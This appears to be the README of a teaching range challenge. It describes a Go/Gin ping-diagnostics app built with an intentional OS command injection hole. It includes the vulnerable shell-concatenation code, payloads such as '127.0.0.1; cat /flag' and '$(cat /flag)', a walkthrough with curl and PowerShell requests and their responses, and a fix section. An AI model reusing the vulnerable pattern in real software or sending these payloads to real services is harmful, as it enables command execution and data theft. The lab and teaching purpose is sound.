# 命令注入（Go · Gin · Debian ping）

> CNS-A 题强化版 · 靶场场景 #5 · `cmdi-go-gin`
>
> **教学靶场声明**：本场景的应用源码**故意包含命令注入漏洞**，仅用于本地隔离环境中的网络安全教学与演练，禁止部署到公网或任何生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `cmdi-go-gin` |
| 漏洞类别 | 命令注入（OS Command Injection），按 `meta.json` 保留为 **OWASP A05:2025** |
| 技术栈 | Go 1.27.5 · Gin v1.13.0 · Debian 12 bookworm-slim · iputils-ping 20221126（`dash` 执行诊断命令） |
| 难度 | easy（按 `meta.json`） |
| 应用端口 | 容器内 `8080`；Compose 默认 `HOST_PORT=8080`，本次验证使用宿主端口 `18005` |
| 容器形态 | **单容器**，服务名 `app`，统一入口 `docker-compose.yml` |
| 资源与安全限制 | `mem_limit: 128m` / `cpus: 1.0` / `pids_limit: 128`；非 root `uid/gid 10001`；`cap_drop: ALL`；`no-new-privileges:true` |
| ping 权限 | 构建期移除 `ping` 的文件 capability，运行期由容器级 `sysctl net.ipv4.ping_group_range: "0 2147483647"` 提供非特权 ICMP datagram socket 权限 |
| flag 位置 | 容器内 `/flag`（`0600`，属主 `netops:netops`），由入口脚本用当前 `FLAG` 写入；应用用环境变量 `FLAG` 做通关校验 |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | `POST /api/diagnose` 将用户 `host` 不经过滤直接拼接进 `/bin/sh -c "ping -c 2 -W 1 <host>"` |
| 修复对照 | 使用 `exec.CommandContext(ctx, "ping", ...)` 参数数组、严格校验主机/IP、最小权限、限制输出与超时；不改变本交付的故意漏洞行为 |

### 界面风格

首页是浅色简洁的 **NetOps 网络巡检 / 连通性诊断** 工具：顶部品牌导航、目标主机输入框、常用目标快捷按钮、诊断结果卡片（退出码、耗时、命令输出）。页面不显示题面、Hint、分值、Flag 提交表单、`/verify` 入口或任何“这是漏洞”的提示；题目说明与提交 Flag 由平台承载。服务端返回的诊断输出在前端只通过 `textContent` 写入 `<pre>`，不使用 HTML 注入汇点，避免额外引入 XSS。

![NetOps 连通性诊断首页](docs/evidence/01-netops-diagnostics.png)

---

## 二、交付物清单

```
challenges/cmdi-go-gin/
├── docker-compose.yml                    # 统一调度入口（服务名 app，FLAG 注入，128m，非 root，ping sysctl）
├── Dockerfile                            # 多阶段构建：golang:1.27.5-bookworm → debian:bookworm-slim
├── .dockerignore                         # 不把 docs/scripts/README 等送进构建上下文
├── .gitignore
├── meta.json                             # 场景元数据契约（保留原 id / A05:2025 / appPort / memoryLimit）
├── flag.txt                              # 开发默认 flag（生产由调度器通过 FLAG 覆盖）
├── docker/
│   └── entrypoint.sh                     # 非 root 入口：FLAG → /flag，exec Gin 应用
├── src/
│   ├── go.mod
│   ├── go.sum                            # 锁定 Gin v1.13.0 及其依赖
│   ├── main.go                           # Gin release 路由、健康检查、/verify、/api/diagnose、静态资源
│   ├── diagnose.go                       # 故意漏洞：/bin/sh -c + ping 拼接；输出限长与结果结构
│   ├── cmd_unix.go                       # Linux 进程组与超时终止
│   ├── cmd_other.go                      # 非 Unix 平台编译占位（仅用于本地交叉编译检查）
│   └── web/
│       ├── index.html                    # 浅色 NetOps 连通性诊断首页
│       └── static/
│           ├── style.css                 # 浅色简洁样式
│           └── app.js                    # fetch 调用诊断 API，textContent 渲染输出
├── scripts/
│   └── smoke_test.py                     # 端到端冒烟测试（仅 Python 标准库，22 项断言）
├── docs/evidence/
│   ├── smoke-test-output.txt             # 主实例最终冒烟输出（22/22）
│   ├── custom-flag-smoke-test-output.txt # 自定义 FLAG 实例 B 冒烟输出（22/22）
│   ├── runtime-inspection.txt            # 非 root、零 capability、内存、日志不泄露 flag 的实测记录
│   ├── build-output.txt                  # 最终镜像构建输出
│   ├── compose-up-output.txt             # 主实例启动/重建输出
│   ├── custom-instance-up-output.txt
│   ├── custom-instance-down-output.txt
│   ├── custom-flag-cross-verify.txt      # A/B 两实例的交叉 /verify 结果
│   └── verification-report.md            # 完整验证报告（环境、请求响应、局限）
└── README.md                             # 本文档
```

`meta.json` 保留原有字段，完整内容见文件；关键字段如下：

```json
{
  "id": "cmdi-go-gin",
  "name": "命令注入（Go/Gin）",
  "category": "命令注入",
  "owasp": "A05:2025",
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 8080,
  "memoryLimit": "128m",
  "flagType": "env",
  "verifyPath": "/verify",
  "difficulty": "easy",
  "timeoutMinutes": 30
}
```

---

## 三、架构与启动流程

```
┌──────────────────── 单个 Docker 容器（非 root uid 10001，mem 128m，cap_drop ALL）────────────────────┐
│                                                                                                    │
│  宿主 HOST_PORT（默认 8080 / 本次验证 18005） → 容器 0.0.0.0:8080                                   │
│  ┌──────────────────────────────── Gin v1.13.0（release 模式）────────────────────────────────┐    │
│  │  GET  /                     内嵌浅色首页（index.html / style.css / app.js，go:embed）      │    │
│  │  GET  /healthz              {"status":"UP","service":"netops-diagnostics"}                 │    │
│  │  POST /api/diagnose         host → /bin/sh -c "ping -c 2 -W 1 <host>"（故意漏洞）           │    │
│  │  POST /verify              环境变量 FLAG 的恒定时间比较                                    │    │
│  └────────────────────────────────────────────────────────────────────────────────────────────┘    │
│         │                                                                                          │
│         └── /bin/sh ──▶ ping（无文件 capability，使用非特权 ICMP datagram socket）                    │
│                       └── 注入的命令（如 cat /flag）也以 uid 10001 运行                              │
│                                                                                                    │
│  入口脚本（uid 10001）：FLAG 环境变量（回退 /app/flag.txt）→ 写入 /flag（0600）→ exec /app/netops      │
└────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

构建阶段（`Dockerfile`）：

1. `golang:1.27.5-bookworm` 中按 `go.mod` / `go.sum` 下载依赖，执行 `CGO_ENABLED=0 go build -trimpath -ldflags="-s -w"`，生成静态二进制 `/out/netops`。
2. `debian:bookworm-slim` 中只安装 `iputils-ping` 与 `libcap2-bin`；随后执行 `setcap -r /usr/bin/ping` 并断言 `getcap /usr/bin/ping` 为空。
3. 创建 `netops`（uid/gid `10001`），预置归属 `10001:10001`、权限 `0600` 的空 `/flag`；复制二进制、入口脚本和开发默认 `flag.txt` 到 `/app`。
4. `USER 10001:10001`，无 root 常驻进程。`/app/netops healthcheck` 子命令用标准库请求 `/healthz`，作为 Compose healthcheck。

启动流程（`docker/entrypoint.sh`）：

1. 读取环境变量 `FLAG`；为空时回退镜像内 `/app/flag.txt`（仅开发用）。移除可能的回车符。
2. 以 `umask 077` 将当前值写入 `/flag`（不打印值，不使用 `set -x`），并 `export FLAG`。
3. `exec /app/netops`，Go 进程接管信号；应用在 `0.0.0.0:8080` 监听，Gin 使用 `ReleaseMode`，HTTP 服务配置了读写超时并支持优雅关闭。

### 3.1 非 root 的 ping 权限

Debian 的 `/usr/bin/ping` 默认带文件 capability `cap_net_raw=ep`。本场景同时要求 `no-new-privileges:true` 与 `cap_drop: ALL`，在这种组合下，非 root 进程 `execve` 带文件 capability 的二进制会因 capability 不在 bounding set 中而报 `Operation not permitted`（本机实测原生 `ping` 确实失败）。处理方式：

- **构建期**用 `setcap -r /usr/bin/ping` 移除该文件 capability；
- **运行期**由 Compose 设置容器级 sysctl `net.ipv4.ping_group_range: "0 2147483647"`，内核允许 gid 10001 使用非特权 ICMP datagram socket；
- 应用进程仍是 uid/gid `10001`，`CapEff`/`CapPrm`/`CapBnd`/`CapAmb` 全为 0，没有为 ping 放开任何 capability，更没有改成 root。

因此建议通过仓库的 Compose 启动（它会带上 sysctl）。若手工 `docker run`，需要同时传入 `--user 10001:10001 --sysctl "net.ipv4.ping_group_range=0 2147483647"`；镜像中的 ping 已移除文件 capability，运行期不要通过 `--cap-add` 等方式加回能力，更不要改成 root。

---

## 四、快速开始

在场景目录 `challenges/cmdi-go-gin/` 下执行。Windows PowerShell 中调用原生 curl 时请使用 `curl.exe`，JSON 请求体建议用 `Invoke-RestMethod`/`Invoke-WebRequest` 的 `-Body` 或 Bash 单引号写法。

```powershell
# 构建并启动（默认宿主端口 8080）
docker compose up -d --build

# 查看状态与日志
docker compose ps
docker compose logs -f app

# 浏览器访问
# http://127.0.0.1:8080

# 健康检查
curl.exe -sS http://127.0.0.1:8080/healthz
# {"service":"netops-diagnostics","status":"UP"}

# 停止并销毁实例
docker compose down
```

本项目实际验证时使用唯一项目名与宿主端口：

```powershell
$env:HOST_PORT = '18005'
docker compose -p cns-cmdi up -d --build
docker compose -p cns-cmdi ps
# 浏览器访问 http://127.0.0.1:18005
Remove-Item Env:HOST_PORT
```

### 4.1 注入自定义 flag（调度器等价操作）

```powershell
# PowerShell
$env:FLAG = 'flag{my-unique-cmdi-flag}'
$env:HOST_PORT = '18085'          # 可选；默认 8080
docker compose -p my-cmdi-project up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
# Bash / Git Bash
FLAG='flag{my-unique-cmdi-flag}' HOST_PORT=18085 docker compose -p my-cmdi-project up -d --build
```

每次实例必须注入不同的 `FLAG`。入口脚本每次启动都会用当前 `FLAG` 覆盖 `/flag`，`/verify` 则比较当前进程环境变量 `FLAG`。已实测 A（开发默认）与 B（自定义 flag）两个实例的注入输出与 `/verify` 结果互不串用，详见验证报告。

### 4.2 调度器对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | Compose service `app`；镜像 `cns-range/cmdi-go-gin:latest` |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | 未设置 `container_name`，不同 `-p` 项目名并发；已实测 `cns-cmdi` 与 `cns-cmdi-custom` 并存 |
| flag 注入 | 环境变量 `FLAG=<唯一值>`（`meta.flagType=env`）；入口写入 `/flag`，应用用同一环境变量校验 |
| flag 回退 | 未注入时 Compose 使用开发默认值（与 `flag.txt` 一致）；生产必须显式注入唯一值 |
| 端口 | 容器内 `8080`；`HOST_PORT` 可覆盖宿主端口（`HOST_PORT=0` 可让 Docker 随机分配）；最终以 `meta.appPort=8080` 为准 |
| 通关校验 | `POST /verify`，`Content-Type: application/json`，请求体 `{"flag":"用户提交值"}`，根据响应 `passed` 布尔值记录通关 |
| 健康检查 | `GET /healthz` 返回 200 `{"status":"UP","service":"netops-diagnostics"}`；Compose 使用镜像内 `/app/netops healthcheck` |
| 资源限制 | Compose 已设置 `mem_limit: 128m`、`cpus: 1.0`、`pids_limit: 128`、`user: "10001:10001"`；调度器可按 `meta.memoryLimit` 覆盖，但不要放宽安全选项 |
| 必需安全选项 | 保留 `cap_drop: ALL`、`no-new-privileges:true` 与 `sysctls: net.ipv4.ping_group_range: "0 2147483647"`，否则正常 ping 可能不可用或违背最小权限设计 |
| 数据生命周期 | 无卷、无持久化数据；组件状态均在内存中。容器 restart 重新执行入口写入 `/flag`，重建实例时使用新的 `FLAG`；平台通关状态由平台保存 |
| 说明 | `/verify` 无须登录；是否可提交由平台控制，不要让实例暴露到公网 |

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 浅色 NetOps 连通性诊断首页；无题面、Hint、分值、Flag 表单、`/verify` 链接 |
| GET | `/static/style.css` | 浅色样式（`text/css; charset=utf-8`） |
| GET | `/static/app.js` | 前端脚本（`text/javascript; charset=utf-8`）；`textContent` 渲染输出 |
| GET | `/healthz` | 健康检查，返回 `200 {"status":"UP","service":"netops-diagnostics"}`，不含 flag 或内部路径 |
| POST | `/api/diagnose` | JSON `{"host":"目标"}`。成功返回 `200` 及诊断结果；空值、超过 512 字符或畸形 JSON 返回 `400`；**故意存在命令注入** |
| POST | `/verify` | **通关校验**。JSON `{"flag":"..."}` → `200 {"passed":true|false}`；缺失、错误、空值、非字符串、畸形 JSON 均返回 `false`；提交值首尾空白会被忽略；使用 `crypto/subtle.ConstantTimeCompare` 比较，不回显期望值 |

### 5.1 `POST /api/diagnose`

请求：

```json
{"host":"127.0.0.1"}
```

成功响应字段：

| 字段 | 类型 | 说明 |
|---|---|---|
| `host` | string | 经 `TrimSpace` 后的用户输入（原样回显在 JSON 中，页面用 `textContent` 显示） |
| `output` | string | 命令的 stdout 与 stderr 合并输出，最多保留 64 KiB；超长时末尾追加截断提示 |
| `exitCode` | int | 进程退出码；超时或被信号终止时为 `-1`，非零退出码如实返回 |
| `durationMs` | int | 本次诊断耗时（毫秒） |
| `timedOut` | bool | 是否触发 8 秒诊断超时 |
| `truncated` | bool | 输出是否被 64 KiB 上限截断 |

说明：

- `host` 只做必填、首尾空白与长度（最多 512 个 Unicode 字符）校验，**故意不校验或过滤 shell 元字符**；这是漏洞成立的前提。
- 实际命令为 `/bin/sh -c "ping -c 2 -W 1 " + host`，命令在独立进程组中运行，8 秒超时后会终止整个进程组；`WaitDelay` 为 2 秒，输出超过 64 KiB 时不会继续占用内存。
- 正常 `127.0.0.1` 会真实发送 2 个 ICMP 探测包；无响应目标可能在约 2 秒内返回非零退出码。
- 该接口没有认证与限流，属于教学靶场的故意设计。

PowerShell 示例：

```powershell
$base = 'http://127.0.0.1:8080'
$body = @{ host = '127.0.0.1' } | ConvertTo-Json -Compress
$r = Invoke-RestMethod -Method Post -Uri "$base/api/diagnose" -ContentType 'application/json' -Body $body
$r | Select-Object host, exitCode, durationMs, timedOut, truncated
$r.output
```

Bash 示例：

```bash
curl -s -X POST http://127.0.0.1:8080/api/diagnose \
  -H 'Content-Type: application/json' -d '{"host":"127.0.0.1"}'
```

### 5.2 `POST /verify`

```powershell
$base = 'http://127.0.0.1:8080'
$body = @{ flag = '<从诊断输出读取的 flag>' } | ConvertTo-Json -Compress
Invoke-RestMethod -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body
# passed
# ------
# True
```

```bash
curl -s -X POST http://127.0.0.1:8080/verify \
  -H 'Content-Type: application/json' -d '{"flag":"<从诊断输出读取的 flag>"}'
# {"passed":true}
```

错误、缺失、空值或非字符串输入都返回 HTTP 200 与 `{"passed":false}`；畸形 JSON 同样返回 `{"passed":false}`。比较前会去除提交值首尾空白，期望值来自启动时环境变量 `FLAG`（去掉首尾空白）；期望值为空时一律不通过。

---

## 六、漏洞说明

### 6.1 漏洞位置与成因

位置：`src/diagnose.go` 的 `runDiagnosis()`。

```go
// 故意保留的漏洞：host 未做任何 shell 元字符过滤，直接拼接进 shell 命令。
command := "ping -c 2 -W 1 " + host
cmd := exec.CommandContext(ctx, "/bin/sh", "-c", command)
```

应用把用户提供的 `host` 直接拼接到 shell 命令字符串，再交给 `/bin/sh -c` 解析。shell 元字符（`;`、`&&`、`||`、反引号、`$()`、换行等）都由 shell 解释，因此输入不是“一个主机参数”，而是可改变命令结构的内容。Go 的 `os/exec` 本身不会自动阻止这种用法：使用 `sh -c` 且拼接不可信输入时，注入依然成立。

这与业务背景是吻合的：这是一个内部网络巡检工具，正常用户只需输入主机名或 IP，后端调用系统 `ping` 并展示输出。问题不在“调用 ping”，而在于“通过 shell 拼接用户输入”。

### 6.2 为什么 `127.0.0.1; cat /flag` 可以读到 flag

输入被拼接后实际执行的命令等价于：

```sh
ping -c 2 -W 1 127.0.0.1; cat /flag
```

`;` 让 shell 在 `ping` 结束后继续执行 `cat /flag`。`/flag` 由入口脚本写入，属主与运行应用相同（uid 10001），权限 `0600`，因此诊断 shell 以同一用户身份可以读取。`runDiagnosis` 把 stdout 与 stderr 合并写入 `output` 字段，所以 `cat` 的输出会出现在诊断结果的“命令输出”区域并由 `/api/diagnose` 返回。退出码取自整个 shell 命令（本例为 `cat` 的 0）。

其他同样成立的注入形式包括 `127.0.0.1 && cat /flag`、`127.0.0.1; id`、`127.0.0.1; exit 7` 等。这里的 8 秒超时、64 KiB 输出上限、进程组终止是可靠性/资源保护措施，**不是**命令注入修复。

### 6.3 Flag 的保护方式与边界

- `/flag` 在镜像构建时只创建为空文件，属主为运行用户；真实值在每次容器启动时由入口脚本从 `FLAG`（或开发回退 `/app/flag.txt`）写入，权限 `0600`。
- 应用不把 `/flag` 作为静态目录提供：没有 `/flag`、`/flag.txt`、`/app/flag.txt` 路由（实测均为 404）；首页、`/healthz`、启动日志与普通请求日志都不包含 flag 值。
- 镜像内仍包含开发回退 `/app/flag.txt`（权限 644，内容为开发默认值），这是为了让无调度器的本地开发可以启动；生产调度必须注入唯一 `FLAG`，此时真实值只在 `/flag` 与进程环境中。
- Flag 只能通过漏洞进入诊断输出，或通过平台调用 `/verify` 间接确认；不能被普通接口直接读取。
- `/verify` 不做认证，这是靶场通常由平台统一控制提交入口的设计；不能把实例直接暴露给不可信网络。

### 6.4 界面不引入额外 XSS

`src/web/static/app.js` 对 `host`、`output`、退出码、耗时等所有服务端字段都使用 `textContent` 写入 DOM，不使用 `innerHTML`、`insertAdjacentHTML`、`outerHTML`、`document.write` 或 `eval`。因此即使诊断输出包含 `</pre><script>...` 这样的文本，页面也只按文本显示。CSP 为 `default-src 'self'; script-src 'self'; style-src 'self'; ...`，并带有 `X-Content-Type-Options: nosniff`、`X-Frame-Options: DENY`、`Referrer-Policy: no-referrer`。

---

## 七、攻击步骤（已逐项实测）

### 7.1 浏览器手动通关

以下以默认宿主端口 `8080` 为例；本次验证实例端口为 `18005`，把地址替换即可。

1. 打开 `http://127.0.0.1:8080`，看到浅色的「NetOps 网络巡检 / 连通性诊断」页面。页面只有品牌顶栏、目标主机输入框、常用目标按钮、开始诊断按钮和诊断结果区域，没有题面、Hint、Flag 表单或 `/verify` 入口。
2. 先在输入框中填入 `127.0.0.1`，点击「开始诊断」。结果卡片显示：目标 `127.0.0.1`、退出码 `0`、耗时约 `1000 ms`，命令输出为真实的 ICMP 回显（`64 bytes from 127.0.0.1: icmp_seq=... ttl=64 ...`，`0% packet loss`）。
3. 清空输入框，填入以下 payload，再次点击「开始诊断」：

   ```text
   127.0.0.1; cat /flag
   ```

   结果卡片的命令输出在 ping 统计信息之后多出当前实例的 flag（形如 `flag{...}`），退出码为 `0`，耗时约 1 秒；页面用普通文本显示这段输出。
4. 把读到的 flag 在 `fd` 平台的「提交 Flag」中提交（平台会调用实例的 `POST /verify`）；本地也可以用下一节的命令直接校验，期望返回 `{"passed":true}`。页面本身不提供提交框。

> 界面截图见 [`docs/evidence/01-netops-diagnostics.png`](docs/evidence/01-netops-diagnostics.png)。

### 7.2 命令行 / 脚本复现

PowerShell（示例使用默认开发 flag，实际实例请替换为注入的 `FLAG`）：

```powershell
$base = 'http://127.0.0.1:8080'

# 1) 健康检查
curl.exe -sS "$base/healthz"
# {"service":"netops-diagnostics","status":"UP"}

# 2) 正常诊断 127.0.0.1
$body = @{ host = '127.0.0.1' } | ConvertTo-Json -Compress
$r = Invoke-RestMethod -Method Post -Uri "$base/api/diagnose" -ContentType 'application/json' -Body $body
$r.exitCode      # 0
$r.durationMs    # 约 1000
$r.output        # 含 "ttl=" 与 "0% packet loss"

# 3) 命令注入读取 /flag
$body = @{ host = '127.0.0.1; cat /flag' } | ConvertTo-Json -Compress
$r = Invoke-RestMethod -Method Post -Uri "$base/api/diagnose" -ContentType 'application/json' -Body $body
$r.exitCode      # 0
$r.output        # ping 输出后附带 flag{...}

# 4) 提交 flag 到 /verify
$body = @{ flag = 'flag{dev_cmdi_go_gin_2026}' } | ConvertTo-Json -Compress
Invoke-RestMethod -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body
# passed
# ------
# True
```

Bash / Git Bash 等价关键命令：

```bash
curl -sS http://127.0.0.1:8080/healthz
curl -s -X POST http://127.0.0.1:8080/api/diagnose \
  -H 'Content-Type: application/json' -d '{"host":"127.0.0.1"}'
curl -s -X POST http://127.0.0.1:8080/api/diagnose \
  -H 'Content-Type: application/json' -d '{"host":"127.0.0.1; cat /flag"}'
curl -s -X POST http://127.0.0.1:8080/verify \
  -H 'Content-Type: application/json' -d '{"flag":"flag{dev_cmdi_go_gin_2026}"}'
```

本机真实验证响应摘要（默认开发 `FLAG=flag{dev_cmdi_go_gin_2026}`）：

```text
# POST /api/diagnose {"host":"127.0.0.1"}
HTTP 200
{"host":"127.0.0.1","output":"PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.048 ms\n64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.039 ms\n\n--- 127.0.0.1 ping statistics ---\n2 packets transmitted, 2 received, 0% packet loss, time 1024ms\n...","exitCode":0,"durationMs":1025,"timedOut":false,"truncated":false}

# POST /api/diagnose {"host":"127.0.0.1; cat /flag"}
HTTP 200
{"host":"127.0.0.1; cat /flag","output":"PING 127.0.0.1 ...\n2 packets transmitted, 2 received, 0% packet loss, time 1007ms\n...\nflag{dev_cmdi_go_gin_2026}\n","exitCode":0,"durationMs":1009,"timedOut":false,"truncated":false}

# POST /verify {"flag":"flag{dev_cmdi_go_gin_2026}"}
HTTP 200 {"passed":true}

# POST /verify {"flag":"flag{definitely_wrong}"}
HTTP 200 {"passed":false}
```

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:8080 --expected-flag "flag{dev_cmdi_go_gin_2026}"
```

脚本只使用 Python 3 标准库，按健康检查、页面约束、前端输出方式、正常诊断、输入校验、`/verify` 负例、真实注入读取 flag、`/verify` 正例、非 root 身份、退出码回显、Flag 静态资源保护共 **22 项断言**逐项输出 `[PASS]`，全部通过时退出码为 0。本机在 `cns-cmdi` 项目 `HOST_PORT=18005` 上实测 **22/22 通过**，输出存档于 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)。另用自定义 `FLAG` 的独立项目 `cns-cmdi-custom`（宿主端口 `18015`）实测 **22/22 通过**，见 [`docs/evidence/custom-flag-smoke-test-output.txt`](docs/evidence/custom-flag-smoke-test-output.txt)。

---

## 八、修复对照

| 根因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| 把 `host` 拼接进 `/bin/sh -c` 命令 | **不经过 shell**，使用参数数组调用程序 | `exec.CommandContext(ctx, "ping", "-c", "2", "-W", "1", host)`，不要把多个参数合并为一个字符串交给 `sh -c` |
| 任意字符串都被当作合法主机 | **严格输入校验 / 白名单**：IP 用 `net.ParseIP`，域名按标签规则校验，拒绝空白、shell 元字符、以 `-` 开头等 | 见下方 `isValidTarget()`；非法输入直接返回 400 |
| ping 需要特权而应用跑在 root | **最小权限**：非 root + `cap_drop: ALL` + `no-new-privileges`，ping 使用 `ping_group_range` 非特权 ICMP socket | 本场景已实现，修复版应保持 |
| flag 文件可被业务进程读取 | 生产环境不在业务容器保存明文；只保存慢哈希或把校验放到隔离服务/密钥管理，即使命令注入也不能直接读到明文 | 本靶场为了教学仍保留 `/flag`，修复版建议改为最小权限隔离 |
| 无限输出、无限等待 | **超时 + 输出上限 + 进程组终止**，防资源耗尽（纵深防御，不能替代根因修复） | 已有 8 秒超时、64 KiB 上限；修复版继续保留 |
| 错误细节回显 | 通用错误响应、服务端日志不记录敏感值 | 诊断启动失败只返回通用 500；不记录 `FLAG` |

### 8.1 安全调用示例

```go
var hostnameLabel = regexp.MustCompile(`^[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?$`)

func isValidTarget(host string) bool {
    if host == "" || len(host) > 253 {
        return false
    }
    if ip := net.ParseIP(host); ip != nil {
        return true
    }
    labels := strings.Split(strings.TrimSuffix(host, "."), ".")
    for _, label := range labels {
        if !hostnameLabel.MatchString(label) {
            return false
        }
    }
    return true
}

func runDiagnosisSafe(ctx context.Context, host string) (diagnosisResult, error) {
    if !isValidTarget(host) {
        return diagnosisResult{}, errInvalidHost
    }
    // 关键：参数作为独立 argv 传入，不经过 shell，也不把 host 拼进命令字符串。
    cmd := exec.CommandContext(ctx, "ping", "-c", "2", "-W", "1", host)
    // 仍复用本场景的 limitedBuffer、超时与进程组终止逻辑。
    // ...
}
```

修复后，`127.0.0.1; cat /flag` 会在 `isValidTarget` 阶段被拒绝并返回 400；即使跳过校验直接传给 `ping`，`exec.CommandContext` 的参数数组也会把它当作一个普通参数，分号不会被 shell 解释，`cat /flag` 不会执行。正常 `127.0.0.1`、`localhost` 仍可工作。

### 8.2 修复后的回归验证建议

- `POST /api/diagnose {"host":"127.0.0.1"}` 返回 200、退出码 0、真实 ICMP 输出。
- `{"host":"127.0.0.1; cat /flag"}`、`{"host":"127.0.0.1 && cat /flag"}`、`{"host":"$(cat /flag)"}` 均返回 400（或按实现返回参数错误的退出码），输出中不得出现 flag。
- `{"host":"127.0.0.1; id"}`、`{"host":"127.0.0.1; exit 7"}`、`{"host":"-c 1 127.0.0.1"}` 不再改变命令结构或被当作 ping 选项。
- `/verify` 对正确 flag 仍返回 `passed:true`，对错误、缺失、空值、非字符串返回 `passed:false`；URL 直接访问 `/flag` 等仍为 404。
- 保留 `/healthz`、首页、`/static/*` 与最小权限配置；更新冒烟测试为“攻击被拦截”的断言。

本交付保留漏洞版供教学使用，修复代码仅作文档对照，不改变运行时行为。

---

## 九、验证记录

测试环境：Windows 11 · Docker 29.10.2（Docker Desktop，Linux 容器）· Docker Compose v5.8.1 · Python 3.14.7 · Node.js v24.21.0（仅用于 `node --check` 校验前端脚本）· Go 1.27.5（宿主编译检查）与 `golang:1.27.5-bookworm` 构建镜像。完整记录见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)，安全与资源实测见 [`docs/evidence/runtime-inspection.txt`](docs/evidence/runtime-inspection.txt)。

| 验证项 | 结果 |
|---|---|
| 镜像构建 | ✅ `cns-range/cmdi-go-gin:latest` 构建成功，约 **135MB**，镜像 ID `ddf19c4bff15`；多阶段构建，运行层仅 Debian minimal + ping 最小依赖 |
| Compose 配置 | ✅ `docker compose -p cns-cmdi config` 可用；`HOST_PORT=18005` 解析为 `18005:8080`，`mem_limit` 128m、`cpus` 1.0、`pids_limit` 128、`user 10001:10001`、`cap_drop ALL`、`no-new-privileges`、ping sysctl 均生效 |
| 启动与健康检查 | ✅ 项目 `cns-cmdi`，容器 `cns-cmdi-app-1`，约 7 秒内 `healthy`；`/healthz` 返回 `{"service":"netops-diagnostics","status":"UP"}` |
| 非 root 与零 capability | ✅ 进程 1 为 `netops`，`Uid/Gid` 均为 10001；`CapEff`/`CapPrm`/`CapBnd`/`CapAmb` 全为 0；`getcap /usr/bin/ping` 为空；`ping_group_range` 为 `0\t2147483647` |
| 正常诊断 | ✅ `POST /api/diagnose {"host":"127.0.0.1"}` 返回 200、`exitCode:0`、真实 ICMP echo（`ttl=`、`0% packet loss`）、耗时约 1 秒；`localhost` 同样成功 |
| 命令注入读取 flag | ✅ `POST /api/diagnose {"host":"127.0.0.1; cat /flag"}` 的 `output` 在 ping 统计后包含当前 flag，`exitCode:0`；`{"host":"127.0.0.1; id"}` 输出 `uid=10001(netops)`；`{"host":"127.0.0.1; exit 7"}` 返回 `exitCode:7` |
| `/verify` 正反例 | ✅ 注入得到的 flag → `{"passed":true}`；错误、缺失、空值、非字符串 → `{"passed":false}` |
| Flag 静态保护 | ✅ `GET /flag`、`/flag.txt`、`/app/flag.txt` 均为 404；首页与 `/healthz` 不含 flag；应用日志中无 `flag{` 字面量 |
| 内存限制 | ✅ 128MiB 限制下 cgroup `memory.peak` 为 **11,505,664 字节 ≈ 10.97 MiB**；`memory.events` 的 `max`/`oom`/`oom_kill` 均为 0；空闲 `docker stats` 约 4.6MiB |
| 冒烟测试 | ✅ **22/22 通过**；输出见 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt) |
| 重启验证 | ✅ `docker compose -p cns-cmdi restart` 后约 5 秒恢复 `healthy`，重新运行冒烟 **22/22 通过**，入口重新写入当前 `/flag` |
| 自定义 FLAG 双实例 | ✅ 实例 B（项目 `cns-cmdi-custom`，端口 18015，`FLAG=flag{custom-cmdi-instance-b-7c4e2a91}`）冒烟 **22/22 通过**；B 拒绝开发默认值，A 拒绝 B 的值；测试后已 `down` 并保持 A 健康 |
| 前端脚本 | ✅ `node --check src/web/static/app.js` 退出码 0；脚本仅用 `textContent` 写入服务端字段；首页无题面/Hint/Flag 表单/`/verify` 入口 |
| 页面截图 | ✅ [`docs/evidence/01-netops-diagnostics.png`](docs/evidence/01-netops-diagnostics.png)（Edge 无头浏览器实际渲染） |

---

## 十、边界说明与注意事项

1. **仅教学使用**：漏洞是刻意保留的。不要暴露到公网、校园网公共网段或生产环境；建议只在调度器分配的内网隔离网络中使用。
2. **Flag 生命周期**：默认开发 flag 为 `flag.txt` 中的值；生产必须由调度器通过 `FLAG` 注入唯一值。入口脚本每次启动把当前 `FLAG` 写入 `/flag`（权限 0600），`/verify` 比较当前环境变量。`docker compose down` 后重建会得到新实例；`restart` 会重新执行入口并写入当前 `FLAG`。不打印 flag 到日志。
3. **镜像内开发回退**：`/app/flag.txt` 仍保存开发默认值，供没有调度器时本地启动；生产注入 `FLAG` 后，真实值不在该文件中。调度器必须显式注入，不能把默认值当生产 flag。
4. **ping 权限依赖 sysctl**：`/usr/bin/ping` 的文件 capability 已在构建期移除；没有容器级 `ping_group_range` sysctl 时，非 root ping 会失败。请使用本 Compose，或手工 `docker run` 时同时传入用户与 sysctl；不要改成 root，也不要加回 `NET_RAW`/文件 capability。
5. **资源保护不是漏洞修复**：8 秒超时、64 KiB 输出上限、512 字符 host 上限、128MiB 内存、128 个 PID、`cap_drop: ALL` 与 `no-new-privileges` 降低滥用影响，但诊断仍能在容器内执行注入命令，这是故意设计。靶场没有认证、限流和 CSRF 保护，应始终由平台在外层隔离并限制访问。
6. **没有持久化**：应用无数据库、无卷；重启后不保留业务状态，只有容器可写层内的 `/flag` 和日志。平台的通关记录由平台保存。
7. **只读根文件系统不支持**：入口需要写 `/flag`，镜像通过预置由 uid 10001 拥有的文件实现无 root 写入；如果调度器强制 `read_only` 根文件系统，需要另行设计（例如 tmpfs 挂载 `/flag` 或独立目录），当前交付未启用该模式。
